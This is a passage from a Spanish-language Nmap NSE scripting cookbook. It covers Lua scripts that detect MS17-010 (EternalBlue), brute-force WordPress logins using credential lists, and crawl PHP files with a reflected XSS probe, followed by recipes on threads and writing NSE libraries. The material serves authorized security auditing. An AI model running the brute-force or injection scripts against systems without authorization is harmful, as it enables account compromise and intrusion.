   ```lua
       local _ , smb_cmd, err = string.unpack("<c4 B I4", smb_header)
       if smb_cmd == 37 then -- El comando SMB para Trans es 0x25
         stdnse.debug1("Valid SMB_COM_TRANSACTION response received")
         --STATUS_INSUFF_SERVER_RESOURCES indica que la máquina no está parcheada
         if err == 0xc0000205 then
           stdnse.debug1("STATUS_INSUFF_SERVER_RESOURCES response received")
           return true
         elseif err == 0xc0000022 then
           stdnse.debug1("STATUS_ACCESS_DENIED response received. This system is likely patched.")
           return false, "This system is patched."
         elseif err == 0xc0000008 then
           stdnse.debug1("STATUS_INVALID_HANDLE response received. This system is likely patched.")
           return false, "This system is patched."
         end
         stdnse.debug1("Error code received:%s", stdnse.tohex(err))
       else
         stdnse.debug1("Received invalid command id.")
         return false, string.format("Unexpected SMB response:%s", stdnse.tohex(err))
       end
   ```
8. Para completar nuestro script, terminamos nuestra función principal `action` con el informe de detección de vulnerabilidad y llamamos a nuestra nueva función `check_ms17010()`:

   ```lua
   action = function(host,port)
     local vuln_status, err
     local vuln = {
       title = "Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)",
       IDS = {CVE = 'CVE-2017-0143'},
       risk_factor = "HIGH",
       description = [[
   A critical remote code execution vulnerability exists in Microsoft SMBv1
    servers (ms17-010).
       ]],
       references = {
         'https://technet.microsoft.com/en-us/library/security/ms17-010.aspx',
         'https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/'
       },
       dates = {
         disclosure = {year = '2017', month = '03', day = '14'},
       }
     }
     local sharename = stdnse.get_script_args(SCRIPT_NAME .. ".sharename") or "IPC$"
     local report = vulns.Report:new(SCRIPT_NAME, host, port)
     vuln.state = vulns.STATE.NOT_VULN
     vuln_status, err = check_ms17010(host, port, sharename)
     if vuln_status then
       stdnse.debug1("This host is missing the patch for ms17-010!")
       vuln.state = vulns.STATE.VULN
     else
       vuln.state = vulns.STATE.NOT_VULN
       vuln.check_results = err
     end
     return report:make_output(vuln)
   end
   ```

### Cómo funciona...

La vulnerabilidad crítica conocida como **EternalBlue** (**MS17-010**) conduce a la **ejecución remota de código** (**RCE**, *Remote Code Execution*) y se propagó rápidamente debido a la cantidad de servicios SMB expuestos. Debido a la complejidad del protocolo, SMB se ha visto afectado por numerosos fallos de seguridad a lo largo de los años. Nmap admite SMB1/2/3 y cuenta con varios scripts NSE para ataques de fuerza bruta, detección de configuración e incluso detección de vulnerabilidades como se mostró anteriormente:

```text
 The NSE script smb-vuln-ms17-010.nse uses the SMB library to start an SMB session and connect to the default share IPC$. It uses the SMB command SMB_COM_TRANSACTION to generate a specific response in unpatched systems that can be used to determine if a host is vulnerable or not. If the response has the status code for STATUS_INSUFF_SERVER_RESOURCES we mark the host as vulnerable and use the library vulns to generate the vulnerability report. -- | smb-vuln-ms17-010:
-- |   VULNERABLE:
-- |   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
-- |     State: VULNERABLE
-- |     IDs:  CVE:CVE-2017-0143
-- |     Risk factor: HIGH
-- |       A critical remote code execution vulnerability exists in Microsoft SMBv1
-- |        servers (ms17-010).
-- |
-- |     Disclosure date: 2017-03-14
-- |     References:
-- |       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
-- |       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
-- |_      https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks
```

### Hay más...

Por el momento, la mayoría de los scripts en Nmap solo admiten SMB1. Aunque se ha añadido soporte para SMB2/3 en algunos scripts, aún puedes proteger tus servidores SMB frente a ataques deshabilitando SMB1, tal como recomienda Microsoft. La mayoría de los scripts fallarán con errores que no indican que SMB1 no es compatible, frenando así a los *script kiddies*.

Escribir comprobaciones de vulnerabilidades a veces puede ser muy sencillo. Antes de la actualización **Fall Creators Update**, la negociación del protocolo SMB2/3 incluía un campo con la hora exacta de arranque. Esta información podía ser útil también para determinar si faltaba un parche que requería reinicio. Por ello, se deshabilitó poco después de que se publicara el script `smb2-vuln-uptime.nse`. ¡Experimenta con ataques SMB y vulnerabilidades más recientes para encontrar buenas coincidencias para Nmap!

## Escritura de scripts de auditoría de contraseñas por fuerza bruta

La auditoría de contraseñas por fuerza bruta se ha convertido en una de las grandes fortalezas de NSE. La biblioteca `brute` permite a los desarrolladores escribir scripts rápidamente para realizar ataques personalizados de fuerza bruta. Nmap ofrece bibliotecas como `unpwd`, que da acceso a una base de datos flexible de nombres de usuario y contraseñas para personalizar aún más los ataques, y la biblioteca `creds`, que proporciona una interfaz para gestionar las credenciales válidas encontradas.

Esta receta te guiará a través del proceso de escritura de tu script de fuerza bruta con las bibliotecas NSE `brute`, `unpwdb` y `creds` para realizar auditorías de contraseñas por fuerza bruta contra aplicaciones web.

### Cómo hacerlo...

Escribamos un script NSE para realizar fuerza bruta contra cuentas de WordPress:

1. Crea el archivo `http-wordpress-brute.nse` y rellena las etiquetas de información obligatorias:

   ```lua
   description = [[
   performs brute force password auditing against Wordpress CMS/blog installations.
   This script uses the unpwdb and brute libraries to perform password guessing. Any successful guesses arestored using the credentials library.
   Wordpress default uri and form names:
   *    Default uri:<code>wp-login.php</code>
   *    Default uservar: <code>log</code>
   *    Default passvar: <code>pwd</code>
   ]]
   author = "Paulino Calderon <calderon()websec.mx>"
   license = "Same as Nmap—See http://nmap.org/book/man-legal.html"
   categories = {"intrusive", "brute"}
   ```
2. Carga las bibliotecas necesarias:

   ```lua
   local brute = require "brute"
   local creds = require "creds"
   local http = require "http"
   local shortport = require "shortport"
   local stdnse = require "stdnse"
   ```
3. Los scripts NSE que utilizan el motor `brute` deben implementar su clase `Driver` de la siguiente manera:

   ```lua
   Driver = {
   new = function(self, host, port, options)
     --Constructor
   end,
   check = function(self)
     --Inicialización de funciones
   end,
   login = function(self)
     --Función de inicio de sesión
   end,
   connect = function(self)
     --Connect se ejecuta antes de la función de inicio de sesión
   end,
   disconnect = function(self)
     --Disconnect se ejecuta después de la función de inicio de sesión
   end
   }
   ```
4. Creemos las funciones correspondientes relevantes para nuestro script.

   La función constructora se encarga de leer los argumentos del script y configurar cualquier otra opción que el script pueda necesitar:

   ```lua
   new = function(self, host, port, options)
   local o = {}
   setmetatable(o, self)
   self.index = self
   o.host = stdnse.get_script_args('http-wordpress- brute.hostname') or host
   o.port = port
   o.uri = stdnse.get_script_args('http-wordpress-brute.uri') or DEFAULT_WP_URI
   o.options = options
   return o
   end,
   ```
5. La función `connect` puede dejarse vacía porque, en este caso, no es necesario conectarse a un socket; estamos realizando un ataque de auditoría de contraseñas por fuerza bruta contra un servicio HTTP y la biblioteca `http` de NSE se encarga de abrir y cerrar los sockets necesarios por nosotros:

   ```lua
   connect = function( self ) return true
   end,
   ```
6. La función `disconnect` también puede dejarse vacía en este script por la misma razón:

   ```lua
   disconnect = function( self ) return true
   end,
   ```
7. La función `check` se utiliza como una comprobación de validez previa antes de comenzar nuestro ataque de contraseñas por fuerza bruta. Ten en cuenta que esta función fue marcada como obsoleta (*deprecated*), y es mejor mover estas comprobaciones a la sección principal de tu script:

   ```lua
   check = function( self )
     local response = http.get( self.host, self.port, self.uri )     stdnse.debug(1, "HTTP GET %s%s", stdnse.get_hostname(self.host),self.uri)
   -- Comprobar si existe el campo de contraseña
   if ( response.status == 200 and response.body:match('type= [\'"]password[\'"]')) then
     stdnse.debug(1, "Initial check passed. Launching brute force attack")
   return true else
     stdnse.debug(1, "Initial check failed. Password field wasn't found")
   end
   return false
   ```
8. Y finalmente, tenemos la función `login`:

   ```lua
   login = function( self, username, password )
   -- Observa la directiva no_cache
     stdnse.print_debug(2, "HTTP POST %s%s\n", self.host, self.uri)
     local response = http.post( self.host, self.port, self.uri,
   {no_cache = true }, nil, { [self.options.uservar] = username, [self.options.passvar]= password } )
   -- Esta redirección nos lleva a /wp-admin if response.status == 302 then
   local c = creds.Credentials:new( SCRIPT_NAME, self.host, self.port )
   c:add(username, password, creds.State.VALID ) return true, brute.Account:new( username, password, "OPEN")
   end
   return false, brute.Error:new( "Incorrect password" ) end,
   ```
9. Dejamos la sección principal del código para inicializar, configurar e iniciar el motor `brute`:

   ```lua
   action = function( host, port ) local status, result, engine
     local uservar = stdnse.get_script_args('http-wordpress- brute.uservar') or DEFAULT_WP_USERVAR
     local passvar = stdnse.get_script_args('http-wordpress- brute.passvar') or DEFAULT_WP_PASSVAR
     local thread_num = stdnse.get_script_args("http-wordpress- brute.threads") or DEFAULT_THREAD_NUM
     engine = brute.Engine:new( Driver, host, port, { uservar = uservar, passvar = passvar } )
     engine:setMaxThreads(thread_num) engine.options.script_name = SCRIPT_NAME status, result = engine:start()
   return result end
   ```

### Cómo funciona...

La biblioteca `brute` permite a los desarrolladores escribir scripts NSE para realizar auditorías de contraseñas por fuerza bruta. La cantidad de scripts de fuerza bruta ha crecido mucho y, actualmente, NSE puede realizar ataques de fuerza bruta contra muchas aplicaciones, servicios y protocolos, tales como los siguientes: **Apache JSserv**, **Back Orifice**, **Joomla**, **Cassandra**, **Citrix PN Web Agent XML**, **CICS**, **CVS**, **DNS**, **Domino Console**, **DPAP**, **IBM DB2**, **WordPress**, **FTP**, **HTTP**, **Asterisk IAX2**, **IMAP**, **Informix Dynamic Server**, **IRC**, **iSCSI**, **IPMI RPC**, **LDAP**, **LibreOffice Impress**, **Couchbase Membase**, **R.P.A Tech Mobile Mouse**, **Metasploit msgrpc**, **Metasploit XMLRPC**, **MongoDB**, **MSSQL**, **MySQL**, **Nessus daemon**, **Netbus**, **Nexpose**, **Nping Echo**, **NJE**, **OpenVAS**, **Oracle**, **pcAnywhere**, **PostgreSQL**, **POP3**, **Redis**, **rlogin**, **rsync**, **RCAP**, **RTSP**, **SIP**, **Samba**, **SMTP**, **SNMP**, **SOCKS**, **SVN**, **Telnet**, **TSO**, **VMware Auth daemon**, **VNC**, **VTAM screens** y **XMPP**.

Para usar esta biblioteca, necesitábamos crear una clase `Driver` y pasarla al motor `brute` como argumento. Cada intento de inicio de sesión creará una nueva instancia de esta clase:

```lua
Driver:login = function( self, username, password )
Driver:check = function( self ) [Deprecated]
Driver:connect = function( self )
Driver:disconnect = function( self )
```

En el script `http-wordpress-brute`, las funciones `connect()` y `disconnect()` devuelven `true` en todo momento porque no fue necesario establecer una conexión previamente, ya que los sockets fueron gestionados directamente por la biblioteca NSE para peticiones HTTP.

La función `login` debe devolver un booleano para indicar su estado. Si el intento de inicio de sesión tuvo éxito, también debe devolver un objeto `Account`:

```text
brute.Account:new( username, password, "OPEN")
```

En este script, también almacenamos las credenciales utilizando la biblioteca `creds` de NSE. Esto permite que otros scripts NSE accedan a ellas, y los usuarios pueden incluso generar informes adicionales basados en los resultados:

```lua
local c = creds.Credentials:new( SCRIPT_NAME, self.host, self.port ) c:add(username, password, creds.State.VALID )
```

Esta es una característica útil al ejecutar múltiples scripts dirigidos al mismo protocolo, ya que cuando un script añade credenciales, el resto puede realizar llamadas autenticadas de forma dinámica incluso si no establecimos ninguna credencial en nuestro comando.

### Hay más...

Las bibliotecas NSE `unpwdb` y `brute` tienen varios argumentos de script que los usuarios pueden ajustar para sus ataques de auditoría de contraseñas por fuerza bruta.

Para usar diferentes listas de nombres de usuario y contraseñas, establece los argumentos `userdb` y `passdb`, respectivamente:

```bash
$ nmap -p80 --script http-wordpress-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt <target>
```

Para finalizar tras encontrar una cuenta válida, utiliza el argumento `brute.firstOnly`:

```bash
$ nmap -p80 --script http-wordpress-brute --script-args brute.firstOnly <target>
```

Para establecer un límite de tiempo de espera diferente, usa el argumento `unpwd.timelimit`. Para ejecutarlo indefinidamente, establécelo en `0`:

```bash
$ nmap -p80 --script http-wordpress-brute --script-args unpwdb.timelimit=0 <target>
$ nmap -p80 --script http-wordpress-brute --script-args unpwdb.timelimit=60m <target>
```

> [!important] Nota importante
> La documentación oficial de estas bibliotecas se puede encontrar en los siguientes sitios:
>
> <http://nmap.org/nsedoc/lib/brute.html>
>
> <http://nmap.org/nsedoc/lib/creds.html> <http://nmap.org/nsedoc/lib/unpwdb.html>
>
> Consulta el *Apéndice B*, *Opciones de auditoría de contraseñas por fuerza bruta*, para conocer más sobre las opciones de configuración disponibles al realizar ataques de auditoría de contraseñas por fuerza bruta.

## Rastreo (*crawling*) de servidores web para detectar vulnerabilidades

Al evaluar la seguridad de aplicaciones web, es necesario realizar ciertas comprobaciones en cada archivo de un servidor web. Por ejemplo, buscar archivos de respaldo olvidados puede revelar el código fuente de la aplicación o contraseñas de bases de datos. NSE admite el rastreo web (*web crawling*) para ayudarnos en tareas que requieren una lista de archivos existentes en un servidor web.

Esta receta te mostrará cómo escribir un script NSE que rastreará un servidor web en busca de archivos con extensión `.php` y realizará una prueba de inyección mediante la variable `$_SERVER["PHP_SELF"]` para encontrar vulnerabilidades de *cross-site scripting* reflejado (*reflected XSS*).

### Cómo hacerlo...

Una tarea habitual que algunos escáneres de seguridad importantes pasan por alto es localizar vulnerabilidades de *cross-site scripting* reflejado en archivos PHP mediante la variable `$_SERVER["PHP_SELF"]`. La biblioteca de rastreo web `httpspider` resulta muy práctica para automatizar esta tarea. Veamos cómo podemos escribir un script:

1. Crea el archivo de script `http-phpself-xss.nse` y rellena las etiquetas de información obligatorias:

   ```text
   description=[[
   Crawls a web server and attempts to find PHP files vulnerable to reflected cross site scripting via the variable
   $_SERVER["PHP_SELF"].
   This script crawls the web server to create a list of PHP files and then sends an attack vector/probe to identify PHP_SELF cross site scripting vulnerabilities
   PHP_SELF XSS refers to reflected cross site scripting vulnerabilities caused by the lack of sanitation of the variable
   <code>$_SERVER["PHP_SELF"]</code> in PHP scripts. This variable is commonly used in php scripts that display forms and when the script file name is needed.
   Examples of Cross Site Scripting vulnerabilities in the variable
   $_SERVER[PHP_SELF]:
   *http://www.securityfocus.com/bid/37351
   *http://software-security.sans.org/blog/2011/05/02/spot-vuln- percentage
   *http://websec.ca/advisories/view/xss-vulnerabilities-mantisbt- 1.2.x
   The attack vector/probe used is: <code>/'"/><script>alert(1)
   </script></code>
   ]]
   author = "Paulino Calderon <calderon()websec.mx>"
   license = "Same as Nmap--See http://nmap.org/book/man-legal.html"
   categories = {"fuzzer", "intrusive", "vuln"}
   ```
2. Carga las bibliotecas necesarias:

   ```lua
   local http = require 'http'
   local httpspider = require 'httpspider'
   local shortport = require 'shortport'
   local url = require 'url'
   local stdnse = require 'stdnse'
   local vulns = require 'vulns'
   ```
3. Define que el script debe ejecutarse cada vez que encuentre un servidor HTTP mediante el alias `shortport.http`:

   ```text
   portrule = shortport.http
   ```
4. Escribe la función que recibirá una URI del rastreador (*crawler*) y enviará una sonda de inyección:

   ```lua
   local PHP_SELF_PROBE = '/%27%22/%3E%3Cscript%3Ealert(1)%3C/script%3E'
   local probes = {}
   local function launch_probe(host, port, uri)
     local probe_response
     --Evitamos repetir sondas porque el crawler puede encontrar la misma URI más de una vez
       if probes[uri] then return false end
   stdnse.debug(1, "%s:HTTP GET %s%s", SCRIPT_NAME, uri, PHP_SELF_PROBE)
   probe_response = http.get(host, port, uri .. PHP_SELF_PROBE)
   --guardar la sonda en la lista para evitar repetirla
   probes[uri] = true
   if check_probe_response(probe_response) then return true end
   return false
   end
   ```
5. Añade la función que comprobará el cuerpo de la respuesta para determinar si un archivo PHP es vulnerable o no:

   ```lua
   local function check_probe_response(response)
   stdnse.debug(3, "Probe response:\n%s", response.body)
   if string.find(response.body,
   "'\"/><script>alert(1)</script>", 1, true) ~= nil then return true
   end
   return false
   end
   ```
6. En la sección principal del script, añadiremos el código que lee los argumentos del script e inicializa el rastreador `http`:

   ```lua
   action = function(host, port)
   local uri = stdnse.get_script_args(SCRIPT_NAME..".uri") or "/"
   local timeout = stdnse.get_script_args (SCRIPT_NAME..'.timeout')
   or 10000
   local crawler = httpspider.Crawler:new(host, port, uri, { scriptname = SCRIPT_NAME } )
   crawler:set_timeout(timeout)
   ```
7. Establece la información de la vulnerabilidad:

   ```lua
   local vuln = {
   title = 'Unsafe use of $_SERVER["PHP_SELF"] in PHP files',
   state = vulns.STATE.NOT_VULN, description = [[
   PHP files are not handling safely the variable
   $_SERVER["PHP_SELF"] causing Reflected Cross Site Scripting vulnerabilities.
   ]],
   references = {
   'http://php.net/manual/en/reserved.variables.server.php', 'https://www.owasp.org/index.php/Cross-
   site_Scripting_(XSS)'
   }
   }
   local vuln_report = vulns.Report:new(SCRIPT_NAME, host,port)
   ```
8. E itera por las páginas para lanzar una sonda si se encuentra un archivo PHP:

   ```lua
   local vulnpages = {} local probed_pages= {}
   while(true) do
     local status, r = crawler:crawl()
     if ( not(status) ) then
       if ( r.err ) then
         return stdnse.format_output(true, "ERROR: %s", r.reason)
       else break end
   end
   local parsed = url.parse(tostring(r.url))
   --Trabajar únicamente con archivos .php
   if ( parsed.path and parsed.path:match(".*.php") ) then
   --El siguiente código de puerto/esquema se tomó de http-backup-finder y es muy práctico =)
   local host, port = parsed.host, parsed.port
   if ( not(port) ) then
     port = (parsed.scheme == 'https') and 443
     port = port or ((parsed.scheme == 'http') and 80)
   end
   local escaped_link = parsed.path:gsub(" ", "%%20")
   if launch_probe(host,port,escaped_link) then
     table.insert(vulnpages,   parsed.scheme..'://'..host..escaped_link..PHP_SELF_PROBE)
   end
   end
   end
   ```
9. Después de esto, nuestra tabla `vulnpages` debería contener nuestra lista de scripts vulnerables. Comprobamos si la tabla contiene al menos un resultado, marcamos el host como vulnerable y rellenamos la lista de páginas afectadas en la columna de información adicional:

   ```lua
   if ( #vulnpages > 0 ) then
     vuln.state = vulns.STATE.EXPLOIT
     vulnpages.name = "Vulnerable files with proof of concept:"
     vuln.extra_info = stdnse.format_output(true, vulnpages)..crawler:getLimitations()
   end
   return vuln_report:make_output(vuln)
   end
   ```
10. Para ejecutar el script, utiliza el siguiente comando:

   ```bash
   $ nmap -p80 --script http-phpself-xss.nse <target>
   ```
11. Si un archivo PHP es vulnerable a *cross-site scripting* mediante la inyección en `$_SERVER["PHP_SELF"]`, la salida del script se verá similar a esto:

   ```text
   PORT  STATE SERVICE REASON
   80/tcp open    http   syn-ack
   http-phpself-xss:
   VULNERABLE:
   Unsafe use of $_SERVER["PHP_SELF"] in PHP files
   State: VULNERABLE (Exploitable)
   Description:
   PHP files are not handling safely the variable
   $_SERVER["PHP_SELF"] causing Reflected Cross Site Scripting vulnerabilities.

   Extra information:
   Vulnerable files with proof of concept: http://calder0n.com/sillyapp/three.php/%27%22/%3E%3Cscript%3Ealert
   (1)%3C/script%3E http://calder0n.com/sillyapp/secret/2.php/%27%22/%3E%3Cscript%3Eal
   ert(1)%3C/script%3E http://calder0n.com/sillyapp/1.php/%27%22/%3E%3Cscript%3Ealert(1)%
   3C/script%3E http://calder0n.com/sillyapp/secret/1.php/%27%22/%3E%3Cscript%3Eal
   ert(1)%3C/script%3E
   Spidering limited to: maxdepth=3; maxpagecount=20;  withinhost=calder0n.com
   References:
   https://www.owasp.org/index.php/Cross-site_Scripting_(XSS) http://php.net/manual/en/reserved.variables.server.php
   ```

### Cómo funciona...

El script `http-phpself-xss` depende de la biblioteca `httpspider`. Esta biblioteca proporciona una interfaz para un rastreador web (*web crawler*) que devuelve un iterador con las URI descubiertas. Esta biblioteca es sumamente útil al realizar pruebas de penetración web, ya que reduce el tiempo de ejecución de varias pruebas que, de otro modo, deberían realizarse manualmente o con una herramienta de terceros.

PHP ofrece a los desarrolladores una variable llamada `$_SERVER["PHP_SELF"]` para recuperar el nombre de archivo del script PHP que se está ejecutando. Desafortunadamente, es un valor que puede ser manipulado mediante datos proporcionados por el usuario, y muchos desarrolladores lo utilizan de forma insegura en sus scripts, provocando vulnerabilidades de *cross-site scripting* reflejado.

Primero, inicializamos un rastreador web. Establecemos la ruta inicial y el valor de tiempo de espera (*timeout*):

```lua
local timeout = stdnse.get_script_args(SCRIPT_NAME..'.timeout') or 10000
local crawler = httpspider.Crawler:new(host, port, uri, { scriptname
= SCRIPT_NAME } )
crawler:set_timeout(timeout)
```

El comportamiento del rastreador web se puede modificar con los siguientes argumentos de biblioteca:

- `url`: la URL base desde la que comenzar el rastreo (*spidering*).
- `maxpagecount`: el número máximo de páginas que se visitarán antes de finalizar.
- `useheadfornonwebfiles`: ahorra ancho de banda utilizando `HEAD` cuando se encuentra un archivo binario. La lista de archivos que no se tratan como binarios está definida en el archivo `/nselib/data/http-web-file-extensions.lst`.
- `noblacklist`: no carga las reglas de lista negra. Esta opción no es recomendable, ya que descargará todos los archivos, incluidos los binarios.
- `withinhost`: filtra las URI fuera del mismo host.
- `withindomain`: filtra las URI fuera del mismo dominio.

Iteramos por las URI para encontrar archivos con la extensión `.php`:

```lua
while(true) do
  local status, r = crawler:crawl()
  local parsed = url.parse(tostring(r.url))
  if ( parsed.path and parsed.path:match(".*.php") ) then
    ...
  end
end
```

Cada URI con la extensión `.php` es procesada y se envía una sonda de inyección para cada una de ellas mediante la función `http.get()`:

```lua
local PHP_SELF_PROBE = '/%27%22/%3E%3Cscript%3Ealert(1)%3C/script%3E' probe_response = http.get(host, port, uri .. PHP_SELF_PROBE)
```

La función `check_probe_response()` simplemente busca el texto inyectado en la respuesta con ayuda de `string.find()`:

```lua
if string.find(response.body, "'\"/><script>alert(1)</script>", 1, true) ~= nil then
  return true
end
return false
```

Tras la ejecución, comprobamos la tabla donde almacenamos las URI vulnerables y las informamos como información adicional:

```lua
if ( #vulnpages > 0 ) then
vuln.state = vulns.STATE.EXPLOIT
vulnpages.name = "Vulnerable files with proof of concept:" vuln.extra_info = stdnse.format_output(true, vulnpages)..crawler:getLimitations()
end
return vuln_report:make_output(vuln)
```

Al aprovechar la biblioteca `vulns` de NSE, podemos generar automáticamente el informe de vulnerabilidad. Si el nivel de detalle (*verbosity*) estuviera habilitado, podríamos haber añadido información adicional en la misma tabla.

### Hay más...

Es recomendable incluir un mensaje para notificar a los usuarios sobre la configuración utilizada por el rastreador web, ya que podría haber finalizado antes de completar una prueba. La función `crawler:getLimitations()` devolverá una cadena que muestra la configuración del rastreador:

```text
Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=scanme.nmap.org.
```

La documentación oficial de la biblioteca `httpspider` se puede encontrar en <http://nmap.org/nsedoc/lib/httpspider.html>.

> [!important] Nota importante
> Para obtener más información sobre la depuración de la ejecución de scripts NSE, consulta el *Apéndice C*, *Depuración de NSE*.

## Trabajo con hilos NSE, variables de condición y *mutexes* en NSE

NSE ofrece un control más preciso sobre el paralelismo de los scripts mediante la implementación de hilos (*threads*), variables de condición y *mutexes*. Cada script NSE normalmente se ejecuta dentro de una *coroutine* o hilo de Lua, pero puede generar hilos trabajadores adicionales si el programador decide hacerlo.

Esta receta te enseñará cómo manejar el paralelismo en NSE.

### Cómo hacerlo...

Los hilos NSE son recomendables para scripts que necesitan realizar operaciones de red en paralelo. Veamos cómo crear hilos NSE y utilizar *mutexes* y variables de condición:

1. Para crear un nuevo hilo NSE, utiliza la función `new_thread()` de la biblioteca `stdnse`:

   ```lua
   local co = stdnse.new_thread(worker_main_function, arg1, arg2, arg3, ...)
   ```
2. Para sincronizar el acceso a un recurso de red, crea un *mutex* sobre un objeto:

   ```lua
   local my_mutex = nmap.mutex(object)
   ```
3. Luego, la función devuelta por `nmap.mutex(object)` se puede bloquear de la siguiente manera:

   ```text
   my_mutex("trylock")
   ```
4. Una vez que hayas terminado de trabajar con él, debes liberarlo con la siguiente función:

   ```text
   "done":
   my_mutex("done")
   ```
5. NSE admite variables de condición para ayudarte a sincronizar la ejecución de los hilos. Para crear una variable de condición, utiliza la función `nmap.condvar(object)`:

   ```lua
   local o = {}
   local my_condvar = nmap.condvar(o)
   ```
6. Después de esto, puedes esperar, señalizar o difundir (*broadcast*) la variable de condición:

   ```text
   my_condvar("signal")
   ```

### Cómo funciona...

Los scripts NSE ceden el control (*yield*) de forma transparente cuando ocurre una operación de red. Los desarrolladores de scripts pueden querer realizar tareas de red en paralelo, como el script `http-slowloris`, que abre varios sockets y los mantiene abiertos de forma concurrente. Los hilos NSE resuelven este problema al permitir que los scripts ejecuten operaciones de red en paralelo.

La función `stdnse.new_thread` recibe como primer argumento la función principal del nuevo trabajador (*worker*). Esta función se ejecutará después de crear el nuevo hilo. Puedes pasar cualquier argumento adicional como parámetros opcionales en `stdnse.new_thread()`:

```lua
local co = stdnse.new_thread(worker_main_function, arg1, arg2, arg3,
...)
```

NSE ignora los valores de retorno del trabajador y estos no pueden generar salida del script. La documentación oficial recomienda utilizar *upvalues*, parámetros de función o entornos para devolver resultados al hilo base.

Tras la ejecución, devuelve la *coroutine* base y una función de consulta de estado. Esta función de consulta de estado devuelve hasta dos valores: los resultados de `coroutine.status` utilizando la *coroutine* base y, si ocurre un error, un objeto de error.

Los *mutexes* u objetos de exclusión mutua se implementaron para proteger recursos como los sockets NSE. Se pueden realizar las siguientes operaciones sobre un *mutex*:

- `lock`: bloquea el *mutex*. Si el *mutex* está ocupado, el hilo trabajador cederá el control y esperará hasta que sea liberado.
- `trylock`: intenta bloquear el *mutex* de forma no bloqueante. Si el *mutex* está ocupado, devolverá `false` (no cederá el control como en la función `lock`).
- `done`: libera el *mutex*. Otros hilos pueden bloquearlo después de esto.
- `running`: esta función no debe usarse en absoluto salvo para depuración, ya que afecta a la recolección de hilos finalizados.

Las variables de condición se implementaron para ayudar a los desarrolladores a coordinar la comunicación entre hilos. Se pueden realizar las siguientes operaciones sobre una variable de condición:

- `broadcast`: reanuda todos los hilos en la cola de la variable de condición.
- `wait`: añade el hilo actual a la cola de espera de la variable de condición.
- `signal`: señaliza un hilo de la cola de espera.

Para estudiar implementaciones de paralelismo en scripts, te recomiendo leer el código fuente de los scripts NSE `broadcast-ping`, `ssl-enum-ciphers`, `firewall-bypass`, `http-slowloris` o `broadcast-dhcp-discover`.

### Hay más...

Lua proporciona una característica interesante llamada *coroutines* (*coroutines*). Cada *coroutine* tiene su propia pila de ejecución. Lo más importante es que podemos suspender y reanudar la ejecución mediante `coroutine.resume()` y `coroutine.yield()`. La función `stdnse.base()` se introdujo para ayudar a identificar si el hilo principal del script sigue ejecutándose; devuelve la *coroutine* base del script en ejecución.

Puedes aprender más sobre *coroutines* en la documentación oficial de Lua:

<http://lua-users.org/wiki/CoroutinesTutorial> <http://www.lua.org/pil/9.1.html>

> [!important] Nota importante
> Para obtener más información sobre la depuración de la ejecución de scripts NSE, consulta el *Apéndice C*, *Depuración de NSE*.

## Escritura de una nueva biblioteca NSE en Lua

Habrá ocasiones en las que te des cuenta de que el código que estás escribiendo podría colocarse en una biblioteca para ser reutilizado por otros scripts NSE. El proceso de escribir una biblioteca NSE es sencillo, y solo hay unas pocas cosas que debemos considerar, como no acceder a variables globales utilizadas por otros scripts.

Esta receta te enseñará cómo crear una biblioteca NSE en Lua.

### Cómo hacerlo...

Crear una biblioteca es similar a escribir scripts. Lo más importante que debes recordar es tener en cuenta el ámbito (*scope*) de las variables con las que estás trabajando. Elige buenos nombres de variables que no se solapen con otras variables utilizadas por los desarrolladores de NSE en sus scripts. Comencemos creando una biblioteca NSE en Lua:

1. Crea un nuevo archivo, `mylibrary.lua`, declara las bibliotecas necesarias que necesites y establece el *upvalue* `_ENV`:

   ```lua
   local math = require "math"
   _ENV = stdnse.module("mylibrary", stdnse.seeall)
   ```
2. Ahora, simplemente escribe las funciones de tu biblioteca (`mylibrary.lua`) y devuelve `_ENV` al final del archivo. La nuestra solo contendrá una función que devuelve el clásico mensaje `"Hello World!"`:

   ```lua
   function hello_word()
    return "Hello World!"
   end
   return _ENV;
   ```
3. Coloca tu nuevo archivo de biblioteca dentro del directorio `/nselib/`. Crea un nuevo script NSE, colócalo en la carpeta de scripts y añade la llamada `require()` para enlazar nuestra nueva biblioteca:

   ```lua
   local mylibrary = require "mylibrary"
   ```
4. Ejecuta tu nuevo método desde tu script. Si no se puede acceder al método, es probable que hayas establecido una asignación de ámbito incorrecta para la función:

   ```text
   mylibrary.hello_world()
   ```

### Cómo funciona...

Las bibliotecas Lua de NSE se almacenan dentro del directorio `/nselib/` en tu directorio de datos configurado. Para crear nuestras bibliotecas, solo tenemos que crear el archivo `.lua` y colocarlo en ese directorio:

```lua
--hello.lua
local stdnse = require "stdnse"
_ENV = stdnse.module("mylibrary", stdnse.seeall)
function foo(msg, name)
  return stdnse.format("%s %s", msg, name)
end
return _ENV
```

Los scripts NSE ahora pueden importar tu biblioteca NSE y llamar a las funciones disponibles:

```lua
local hello = require "hello"
...
hello.foo("Hello", "Martha")
```

Es importante documentar bien tu biblioteca antes de enviarla a <http://insecure.org/> para ayudar a otros desarrolladores a comprender rápidamente el propósito y la funcionalidad de tu nueva biblioteca.

### Hay más...

Para evitar sobrescribir por error variables globales usadas en otros scripts, incluye el módulo `strict.lua`. Este módulo te alertará cada vez que accedas o modifiques variables globales no declaradas en tiempo de ejecución.

Para obtener más información sobre la depuración de la ejecución de scripts NSE, consulta el *Apéndice C*, *Depuración de NSE*.

## Escritura de una nueva biblioteca NSE en C/C++

Las bibliotecas NSE en Lua son las preferidas, pero NSE también admite módulos en C/C++ a través de la API C de Lua. Esto solo se recomienda si requieres un mejor rendimiento o si estás integrando un proyecto ya existente.

Esta receta te enseñará cómo crear una biblioteca NSE en C/C++.

### Cómo hacerlo...

Veamos el proceso para crear una biblioteca en C y acceder a ella con la API C de Lua. Nuestro módulo solo contendrá una única función que imprime un mensaje en pantalla:

1. Crea los archivos de código fuente y cabecera de tu biblioteca. Los nombres de archivo de las bibliotecas en C deben llevar el prefijo `nse_`. Para nuestra biblioteca de prueba, necesitaremos `nse_test.cc` y `nse_test.h`. Primero, crea `nse_test.cc` y pega el siguiente código:

   ```text
   extern "C" {
     #include "lauxlib.h"
     #include "lua.h"
   }
